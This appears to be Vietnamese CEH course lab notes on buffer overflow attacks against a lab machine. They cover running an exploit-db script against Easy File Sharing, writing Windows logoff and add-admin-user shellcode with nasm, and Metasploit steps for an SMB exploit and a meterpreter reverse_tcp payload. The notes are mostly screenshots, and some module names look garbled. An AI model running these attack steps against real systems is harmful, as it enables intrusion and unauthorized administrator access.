---
title: "BUFFER OVERFLOW"
date: 2020-06-17
category: "CEH"
excerpt: "Chuan bi: Tan cong File sharing bang shell code."
cover: "/images/buffer-overflow-image-93.png"
draft: false
---1. **Gioi thieu**
2. App

B1: lap trinh

B2: Bien dich

B3: Thuc thi

Trang :labceh.com

User: user

Pass:hello

**C**huan bi: Tan cong File sharing bang shell code.

Chuan bi:

1\. Python 2.7

2\. Vulnerability: Easy File sharing (www.sharing-file.com)

3\. Payload: exploit-db.com

(\\\\192.168.16.15\\share)

\=> exploit: cmd

        cd \\

        cd python27

        test.py <IP> 80

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

Writing shellcode: Logoff

Chuan bi:

1\. C++

2\. Cygwin

        - Local Directory (Not Internet)     

        - Devel: binutils, nasm

Shellcode:

B1: Searching: API shutdown/logoff + Address

        - API: ExitWindowsEx(UINT uflags, DWORD reason)

        - Address:

               + Compile: arwin.c -> arwin.exe

               (Module 5: -Inclass-\\Bufferoverflow-ANI.zip -> extract: c:\\)

               + cmd: c:\\>arwin.exe user32.dll ExitWindowsEx -> 0x77d89e6d

B2: Writing shellcode:

        - Open cygwin Terminal

        - Create file: C:\\cygwin\\Home\\Administrator\\shell.asm

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        xor ebx,ebx

        push ebx

        push ebx

        mov ebx,0x77d89e6d

        call ebx

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        - Compile:

               nasm -f elf shell.asm          --> shell.o

               ld -o shell shell.o            --> shell

        - Extract shell:

               objdump -d shell  or Module 6\\ Reverse Engineering\\010editor

- F:\\Others\\C++

![](/images/buffer-overflow-image-41.png)

![](/images/buffer-overflow-image-42.png)

F:\\Others\\Cygwin

![](/images/buffer-overflow-image-43.png)

![](/images/buffer-overflow-image-44.png)

![](/images/buffer-overflow-image-45.png)

![](/images/buffer-overflow-image-46.png)

Cai python. Ta co the vao trang chu python de download ve.

![](/images/buffer-overflow-image-47.png)

![](/images/buffer-overflow-image-48.png)

![](/images/buffer-overflow-image-49.png)

![](/images/buffer-overflow-image-50.png)

Tien hanh: truoc tien ta vao trang

![](/images/buffer-overflow-image-51.png)

![](/images/buffer-overflow-image-52.png)

![](/images/buffer-overflow-image-53.png)

![](/images/buffer-overflow-image-54.png)

**Ta se download ve test thu. Tren may victim sau khi download ve va cau hinh nhu ben duoi**

![](/images/buffer-overflow-image-55.png)

![](/images/buffer-overflow-image-56.png)

NHU VAY TREN MAY VICTIM DA MO DC CALC ROI.

![](/images/buffer-overflow-image-57.png)

**Tiep theo ta se tuy bien chung, ta se kich hoat dich vu logoff may victim.**

**B1: Z:\\E\\05. System Hacking\\- InClass -\\BufferOverflow-ANI**

![](/images/buffer-overflow-image-58.png)

**GIAI NE XONG CHAY CRWIN.C**

![](/images/buffer-overflow-image-59.png)

![](/images/buffer-overflow-image-60.png)

![](/images/buffer-overflow-image-61.png)

**SAU KHI XONG VA COPY CHUNG VAO O C:\\ GOC ,CHUNG TA SEARCH GOOGLE LENH LOGOFF API , TIM HIEU CHUNG CHO CHUNG TA LAM NHUNG DONG TAC NAO.**

![](/images/buffer-overflow-image-62.png)

![](/images/buffer-overflow-image-63.png)

![](/images/buffer-overflow-image-64.png)

**CHAY LENH CDM MO FILE ARWIN.EXE DE LAY THONG SO LENH LOGOFF TREN MAY TINH WIN 7 NAM THU MUC NAO, VA CO THAM SO BAO NHIEU DE CHUNG TA CRWIN DOI SANG HEC**

![](/images/buffer-overflow-image-65.png)

![](/images/buffer-overflow-image-66.png)

\- Create file: C:\\cygwin\\Home\\Administrator\\logoff.asm

\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_\_

        xor ebx,ebx

        push ebx

        push ebx

        mov ebx, 0x772306c7

        call ebx

![](/images/buffer-overflow-image-67.png)

Chay a

\- Compile:

               nasm -f elf logoff.asm         --> logoff.o

               ld -o logoff logoff.o          --> logoff

               objdump -d logoff

![](/images/buffer-overflow-image-68.png)

![](/images/buffer-overflow-image-69.png)

<figure>

![](/images/buffer-overflow-image-70.png)

<figcaption>

  

</figcaption>

</figure>

Dan vao notpad

![](/images/buffer-overflow-image-71.png)

![](/images/buffer-overflow-image-72.png)

![](/images/buffer-overflow-image-73.png)

![](/images/buffer-overflow-image-74.png)

![](/images/buffer-overflow-image-75.png)

\- Extract shell:

               objdump -d shell  or Module 6\\ Reverse Engineering\\010editor

**LAB: Tan cong buffer overflow filesharing, tao user add group administrator:**

**B1: vao trang filesharing download, cai dat.**

![](/images/buffer-overflow-image-76.png)

![](/images/buffer-overflow-image-77.png)

B2: truy cap [https://www.exploit-db.com/](https://www.exploit-db.com/) search tu khoa file sharing double-click

![](/images/buffer-overflow-image-78.png)

![](/images/buffer-overflow-image-79.png)

![](/images/buffer-overflow-image-80.png)

**B3: lay api windows bang arwin.exe voi tu khoa “Kernel32.dll WinExec”**

**E:\\05. System Hacking\\- InClass -\\BufferOverflow:**

**Extract File C:\\**

![](/images/buffer-overflow-image-81.png)

![](/images/buffer-overflow-image-82.png)

![](/images/buffer-overflow-image-83.png)

Start -run -cmd

![](/images/buffer-overflow-image-84.png)

![](/images/buffer-overflow-image-85.png)

**And save:**

**Start run Cygwin Terminal:**

**Nhap 3 lenh: chuyen doi shell sang so Hex:**

               **_Nasm -f elf adduser.asm_**

            **_Ld -o adduser adduser.o          Objdump -d adduser_**

![](/images/buffer-overflow-image-86.png)

E:\\06. Malware Threats\\- InClass - \\- Reverse Engineering -\\010Editor.exe. run

![](/images/buffer-overflow-image-87.png)

![](/images/buffer-overflow-image-88.png)

Start - run - notepad

![](/images/buffer-overflow-image-89.png)

![](/images/buffer-overflow-image-90.png)

![](/images/buffer-overflow-image-91.png)

![](/images/buffer-overflow-image-92.png)

![](/images/buffer-overflow-image-93.png)

**Run file 39008.py and Start - Run - CMD**

![](/images/buffer-overflow-image-94.png)

![](/images/buffer-overflow-image-95.png)

**LAB: Tan cong win 8.1 loi SMB ”ms17\_101”**

**Chuan bi:**

- **May kali linux**
- **May win 8.1 (tao user : admin , pass: 123 )**

**Lenh: terminal**

**Msfconsole**

**_Search ms17\_101_**

**_Use exploit/windows/smb/ms17\_101\_eternalue\_win8_** **(loi smb tren win 8_)_**

**_Show options (_** **lenh kiem tra can lam nhung gi )**

**_Set RHOST <targer ip victim>_**

**_Set smb<user victim>_**

**_Set smb<pass victim>_**

**_Set payload windowns/x64/meterpreter/reverse\_tcp (_****kieu tan cong _)_**

**_Set LHOST<_****tager ip hacker_\>_**

**_Exploit (tien hanh tan cong)_**

**_Sysinfo (_kiem tra thong so may victim_)_**

![](/images/buffer-overflow-image-96.png)

![](/images/buffer-overflow-image-97.png)

![](/images/buffer-overflow-image-98.png)

![](/images/buffer-overflow-image-99.png)

![](/images/buffer-overflow-image-100.png)

![](/images/buffer-overflow-image-101.png)

![](/images/buffer-overflow-image-102.png)

![](/images/buffer-overflow-image-103.png)

![](/images/buffer-overflow-image-104.png)

![](/images/buffer-overflow-image-105.png)

![](/images/buffer-overflow-image-106.png)

![](/images/buffer-overflow-image-107.png)

![](/images/buffer-overflow-image-108.png)

**METASPLOIT**

**Tan cong buffer overflow filesharing**

**run: msfconsole**

**search: search easyfile**

**Choose exploit: use exploits/windows/http/easyfilesharing\_post**

**Options: show options**

**set varibles: set RHOST 192.168.16.xx**

**shellcode: set payload windows/meterpreter/reverse\_tcp**

**show options**

**Chuan bi:**

- **May kali linux**
- **May win 7 (download file sharing va cai dat )**

**Tien hanh lab: may win 7 download file sharing va cai dat**

![](/images/buffer-overflow-image-109.png)

![](/images/buffer-overflow-image-110.png)

**Tren may hacker mo terminal:**

![](/images/buffer-overflow-image-111.png)

![](/images/buffer-overflow-image-112.png)

![](/images/buffer-overflow-image-113.png)

![](/images/buffer-overflow-image-114.png)

![](/images/buffer-overflow-image-115.png)

![](/images/buffer-overflow-image-116.png)

![](/images/buffer-overflow-image-117.png)

![](/images/buffer-overflow-image-118.png)

![](/images/buffer-overflow-image-119.png)

![](/images/buffer-overflow-image-120.png)

![](/images/buffer-overflow-image-121.png)

![](/images/buffer-overflow-image-122.png)

![](/images/buffer-overflow-image-123.png)

![](/images/buffer-overflow-image-124.png)

![](/images/buffer-overflow-image-125.png)

![](/images/buffer-overflow-image-126.png)

Nhu vay chung ta da khai thac dc loi filesharing tren kali linux
